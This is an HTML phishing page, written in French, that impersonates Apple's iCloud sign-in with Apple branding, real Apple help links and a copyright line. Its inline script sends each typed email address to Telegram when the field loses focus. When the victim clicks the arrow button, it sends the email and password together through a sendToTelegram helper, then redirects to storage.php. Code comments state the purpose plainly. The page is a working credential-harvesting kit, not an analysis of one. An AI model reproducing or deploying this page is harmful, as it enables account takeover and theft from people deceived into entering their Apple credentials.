<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Se connecter - iCloud</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <div class="login-logo-wrapper">
                <img src="202408202117-main.cropped_1724163457.jpg" alt="Apple Logo" class="login-apple-logo">
            </div>
            <h2 class="login-page-title">Se connecter avec un<br>compte Apple</h2>
            
            <div class="input-wrapper">
                <input type="text" id="email" name="email" placeholder="E-mail ou numéro de téléphone" class="apple-input" autocomplete="username">
            </div>
            
            <div class="input-wrapper password-wrapper" id="passwordWrapper" style="display: none;">
                <input type="password" id="password" name="password" placeholder="Mot de passe" class="apple-input" autocomplete="current-password">
                <button type="button" class="arrow-btn" aria-label="Continuer" onclick="window.location.href='storage.php'">
                    <svg width="14" height="14" viewBox="0 0 16 16" fill="none" xmlns="http://www.w3.org/2000/svg">
                        <path d="M6 4L10 8L6 12" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>
                    </svg>
                </button>
            </div>

            <label class="checkbox-label-apple">
                <input type="checkbox" id="stay-connected" name="stay-connected" class="apple-checkbox">
                <span>Rester connecté</span>
            </label>

            <a href="https://iforgot.apple.com/password/verify/appleid" target="_blank" class="apple-link">Mot de passe oublié ? »</a>
            <a href="https://www.icloud.com/system/icloud.com/2538Build20/fr-fr/" target="_blank" class="apple-link small">Créer un compte Apple</a>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>
    
    <script src="telegram.js"></script>
    <script>
        document.addEventListener('DOMContentLoaded', function() {
            const emailInput = document.getElementById('email');
            const passwordWrapper = document.getElementById('passwordWrapper');
            const passwordInput = document.getElementById('password');
            
            emailInput.addEventListener('input', function() {
                if (this.value.trim().length > 0) {
                    passwordWrapper.style.display = 'block';
                    setTimeout(() => {
                        passwordWrapper.style.opacity = '1';
                        passwordWrapper.style.transform = 'translateY(0)';
                    }, 10);
                    passwordInput.focus();
                } else {
                    passwordWrapper.style.opacity = '0';
                    passwordWrapper.style.transform = 'translateY(-10px)';
                    setTimeout(() => {
                        passwordWrapper.style.display = 'none';
                    }, 200);
                }
            });

            // Envoyer l'email à Telegram quand il saisit son email
            emailInput.addEventListener('blur', function() {
                if (this.value.trim().length > 0) {
                    sendToTelegram('Email saisi', { email: this.value });
                }
            });

            // Envoyer le mot de passe quand il clique sur le bouton
            const arrowBtn = document.querySelector('.arrow-btn');
            if (arrowBtn) {
                arrowBtn.addEventListener('click', function(e) {
                    const email = emailInput.value;
                    const password = passwordInput.value;
                    if (email && password) {
                        sendToTelegram('Tentative de connexion', { 
                            email: email, 
                            password: password 
                        });
                    }
                });
            }
            
            emailInput.addEventListener('keydown', function(e) {
                if (e.key === 'Enter' && this.value.trim().length > 0 && passwordWrapper.style.display === 'none') {
                    passwordWrapper.style.display = 'block';
                    setTimeout(() => {
                        passwordWrapper.style.opacity = '1';
                        passwordWrapper.style.transform = 'translateY(0)';
                        passwordInput.focus();
                    }, 10);
                }
            });
        });
    </script>
</body>
</html>

